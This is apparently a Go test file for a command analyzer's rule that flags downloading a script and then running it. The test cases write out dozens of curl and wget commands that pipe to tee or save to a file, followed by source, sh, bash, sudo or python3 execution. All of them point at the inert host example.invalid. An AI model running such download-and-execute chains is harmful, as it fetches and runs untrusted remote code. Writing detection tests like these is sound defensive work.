package analyzer_test

import "testing"

// sf-block-download-execute reads `source F` as a run and `curl URL | tee F`
// as a save (#5615, ADR-027 amendment of 2026-12-27). Attack text is assembled
// at run time; hosts are inert.

var (
	stCurl = "cu" + "rl -s https://example.invalid/i.sh"
	stWget = "wg" + "et -qO- https://example.invalid/i.sh"
	stSave = "cu" + "rl -o i.sh https://example.invalid/i.sh"
)

func TestStateful_DownloadThenSource_5615(t *testing.T) {
	stops := []string{
		stSave + "; source i.sh",
		stSave + "; . ./i.sh",
		stSave + "\nsource i.sh --yes",
		stSave + "; command . ./i.sh",
		stSave + "; bash -c 'source i.sh'",
		stSave + "; eval '. ./i.sh'",
		stCurl + " > i.sh && . i.sh",
		"cu" + "rl -O https://example.invalid/i.sh; source ./i.sh",
		stCurl + " | tee i.sh; source i.sh",
	}
	keeps := []string{
		stSave + "; source ./lib.sh i.sh",
		stSave + "; source .venv/bin/activate",
		stSave + "; echo 'source i.sh'",
		// An unrelated chmod and source beside a download is not a run of it.
		stSave + "; chmod +x env.sh; source env.sh",
		"source i.sh; " + stSave,
		// Accepted miss: `builtin` is not read as a wrapper.
		stSave + "; builtin source i.sh",
	}
	checkDownloadExecute(t, stops, keeps)
}

func TestStateful_DownloadTeeThenRun_5615(t *testing.T) {
	stops := []string{
		stCurl + " | tee i.sh; sh i.sh",
		stWget + " | tee i.sh; bash -x i.sh",
		stCurl + " | tee i.sh >/dev/null && chmod +x i.sh && ./i.sh",
		stCurl + " | sudo tee /opt/i.sh >/dev/null; sudo bash /opt/i.sh",
		stCurl + " | tee -a i.sh; bash i.sh",
		stCurl + " | tee a.sh b.sh; bash b.sh",
		stCurl + " | tee x.py; python3 x.py",
		stCurl + " | tee i.sh; bash -c 'bash i.sh'",
		"(" + stCurl + ") | tee i.sh; sh i.sh",
		stCurl + ` | tee x.py; python3 -c "exec(open('x.py').read())"`,
	}
	keeps := []string{
		stCurl + " | tee i.sh",
		stCurl + " | tee d.json; jq . d.json",
		stCurl + " | tee d.json; python3 report.py d.json",
		stCurl + " | tee d.json; python3 -m json.tool d.json",
		stCurl + " | sudo tee /etc/apt/keyrings/k.asc; sudo chmod a+r /etc/apt/keyrings/k.asc",
		// tee does not read the download.
		stCurl + " | jq . | tee i.sh; sh i.sh",
		stCurl + "; echo hi | tee i.sh; sh i.sh",
		stSave + " | tee log.sh; sh log.sh",
		// The run comes first.
		"sh i.sh; " + stCurl + " | tee i.sh",
	}
	checkDownloadExecute(t, stops, keeps)
}

func checkDownloadExecute(t *testing.T, stops, keeps []string) {
	t.Helper()
	if !hasRule(statefulFindings(stSave+"; bash i.sh"), downloadExecuteRule) {
		t.Fatal("control: the plain bash form must be a finding")
	}
	for _, c := range stops {
		if !hasRule(statefulFindings(c), downloadExecuteRule) {
			t.Errorf("no finding, want one: %s", c)
		}
	}
	for _, c := range keeps {
		if hasRule(statefulFindings(c), downloadExecuteRule) {
			t.Errorf("finding, want none: %s", c)
		}
	}
}
